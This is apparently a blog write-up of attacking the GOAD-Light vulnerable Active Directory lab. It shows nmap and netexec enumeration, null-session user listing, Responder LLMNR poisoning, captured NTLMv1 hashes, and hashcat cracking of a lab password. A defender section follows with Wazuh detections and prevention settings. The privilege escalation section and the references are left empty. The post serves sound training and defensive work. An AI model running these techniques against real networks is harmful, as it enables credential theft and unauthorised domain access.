---
layout: post
title: "GOAD-Light: A Game of Thrones themed vulnerable AD lab"
tags: AD 
platform: "https://orange-cyberdefense.github.io/GOAD/"
difficulty: "Easy"
---

## Summary

GOAD-Light is a set of 3 VMs (2 DCs and a Windows Server) with a full AD environment populated with users and OUs named after popular Game of Thrones characters and places. With this lab, I was able to practice offensive techniques beginning with user enumeration, all the way up to full domain compromise. This post covers the attack path from the red team side, then the same activity from the blue team side: what it looks like in logs, how to detect it, and how to prevent it.

**Scope:** The 3 VMs were setup in my own home lab on virtualbox, and attacked with a Kali Linux virtual machine. No real systems were tested.

<!--red-->

## 1. Recon

First we started off with an nmap scan to check for open ports, as well as crackmapexec over smb to enumerate domain and host information.

```bash
nmap -sC -sV -oN scan.txt 192.168.56.1/24

netexec smb 192.168.56.10 192.168.56.11
                                       
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
```

The first host (192.168.56.10) in our scans reveals ports for SMB, LDAP, Kerberos, DNS, RDP, and WinRM. Standard stuff for a Domain Controller. We also get the DC computer name KINGSLANDING on the Domain sevenkingdoms.local. 

The second host (192.168.56.11) has the same ports and also appears to be a second Domain Controller with the computer name WINTERFELL in another domain in the forest; north.sevenkingdoms.local

Host number 3's scans (192.168.56.22) show a Microsoft SQL Server with port 1433, SMB on 445, RDP on 3389, and WinRM on 5985. Interestingly enough, port 80 is also open, and reveals a site to upload files.

## 2. User Enumeration

**Null SMB Sessions**

From our netexec scans we immediately see that Null Sessions are enabled. This provides a direct opportunity to enumerate users, groups, password policies, etc. 

```bash
netexec smb 192.168.56.10 192.168.56.11 --users
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.11   445    WINTERFELL       -Username-                    -Last PW Set-       -BadPW- -Description-                                    
SMB         192.168.56.11   445    WINTERFELL       Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         192.168.56.11   445    WINTERFELL       arya.stark                    2026-11-18 19:03:37 0       Arya Stark 
SMB         192.168.56.11   445    WINTERFELL       sansa.stark                   2026-11-18 19:06:38 0       Sansa Stark 
SMB         192.168.56.11   445    WINTERFELL       brandon.stark                 2026-11-18 19:06:41 0       Brandon Stark 
SMB         192.168.56.11   445    WINTERFELL       rickon.stark                  2026-11-18 19:06:43 0       Rickon Stark 
SMB         192.168.56.11   445    WINTERFELL       hodor                         2026-11-18 19:07:19 0       Brainless Giant 
SMB         192.168.56.11   445    WINTERFELL       jon.snow                      2026-11-18 19:07:04 0       Jon Snow 
SMB         192.168.56.11   445    WINTERFELL       samwell.tarly                 2026-11-18 19:07:06 0       Samwell Tarly (Password : Heartsbane) 
SMB         192.168.56.11   445    WINTERFELL       jeor.mormont                  2026-11-18 19:07:09 0       Jeor Mormont 
SMB         192.168.56.11   445    WINTERFELL       sql_svc                       2026-11-18 19:07:11 0       sql service 
SMB         192.168.56.11   445    WINTERFELL       [*] Enumerated 10 local users: NORTH

```

This yielded 10 valid users for the north.sevenkingdoms.local domain, as well as a password in the description field for samwell.tarly. We'll see what he can do later.

**LLMNR Poisoning**

Another tactic we can try to find user credentials is LLMNR Poisoning with Responder. When a Windows machine can't resolve a name through DNS, it falls back to broadcasting across the local network over LLMNR. First host to reply wins!
An attacker on the subnet can intercept this request and reply "that's me!", resulting in the victim attempting to authenticate to our machine, handing over a NetNTLM challenge-response for the user's credentials.

```bash
sudo responder -I eth0 -v

[SMB] NTLMv1-SSP Client   : fe80::2c7f:e16f:1fea:6ce8
[SMB] NTLMv1-SSP Username : NORTH\eddard.stark
[SMB] NTLMv1-SSP Hash     : eddard.stark::NORTH:A60E568C7D65369900000000000000000000000000000000:4A76C95850A362A1F4E820DC966D67C36E56D031D4A51E36:713169a4a64c9deb                                                                                                                                                            
[SMB] NTLMv1-SSP Client   : fe80::2c7f:e16f:1fea:6ce8
[SMB] NTLMv1-SSP Username : NORTH\robb.stark
[SMB] NTLMv1-SSP Hash     : robb.stark::NORTH:9255DF1418DA162600000000000000000000000000000000:A37F1B257799BFB6FCE85C49F42783CB90AF5409A8F61A05:76b110d56ef1020e
```

We catch 2 hashes for users robb.stark and eddard.stark and are able to crack one with hashcat using the popular rockyou.txt wordlist and mode 5500 for NetNTLMv1.

```bash
└─$ hashcat -m 5500 --force -a 0 responder.hashes /usr/share/wordlists/rockyou.txt --show
robb.stark::NORTH:7e42a11a5f179f4200000000000000000000000000000000:b8f32d37833104ddaecb0acdc9e4c500ff8eae25362ba82d:374ec9071a711d7e:sexywolfy
```
The hash for eddard.stark could not be cracked with this wordlist. We could always try others but the hash itself is good enough to be used for Pass-The-Hash attacks as well.


## Privilege escalation

<!--blue-->

## What defenders would see

## 1 . Detecting Null SMB Sessions

The null session enumeration against `winterfell` showed up in Wazuh as a successful anonymous network logon (Windows Event ID 4624, logon type 3) from the attacker box, `192.168.56.104`. The rule fired 26 times, which fits NetExec opening a fresh session for each query. The alert is easy to dismiss because the rule description says "possible pass-the-hash." No hash was used here. The attacker authenticated with no credentials at all, and that is the real problem.

**Prevention**
1. **Restrict anonymous access.** Set the policy *Network access: Do not allow anonymous enumeration of SAM accounts and shares*, set `RestrictAnonymous` to 1 or higher, and set `RestrictNullSessAccess` to 1. Make sure `NullSessionPipes` and `NullSessionShares` are empty.
2. One of the enumerated accounts has a plaintext password in the description. This is obviously not best practice and should be avoided.

**MITRE ATT&CK Mapping**

T1550.002 (Pass the Hash), T1078.002 (Domain Accounts)
Notes: Wazuh matched on NTLM plus a network logon, which is the pattern a pass-the-hash rule looks for. An anonymous logon matches it too, so the MITRE mapping here is a false lead. The rule still did its job by surfacing the activity, but an analyst has to read the account name before trusting the label.

## 2. LLMNR Poisoning

Running Responder (`sudo responder -I eth1 -v`) captured NTLMv1 hashes for two domain users, `NORTH\eddard.stark` (twice) and `NORTH\robb.stark`, after winterfell broadcast lookups for names that don't exist (`Bravos` and `Meren`) and the attacker answered them. Responder poisoned LLMNR and mDNS, and answered both the IPv4 address and an IPv6 link-local address. Wazuh's default ruleset did not alert on any part of this. The only related event was a routine Windows logon success (rule 60106, level 3) that says nothing about name resolution, the attacker, or the stolen credentials.

**Prevention**
1.  **Disable LLMNR** with the GPO *Computer Configuration > Administrative Templates > Network > DNS Client > Turn off multicast name resolution*.
2.  **Use strong, unique passwords,** since a captured hash is only as useful as the attacker's ability to crack it. The hash for robb.stark cracked likely because it was simple in complexity (all lowercase, no numbers, special characters, etc)

<!--end-->

## References

- [TOOL OR DOCUMENTATION LINK]
- [ANOTHER HELPFUL RESOURCE]
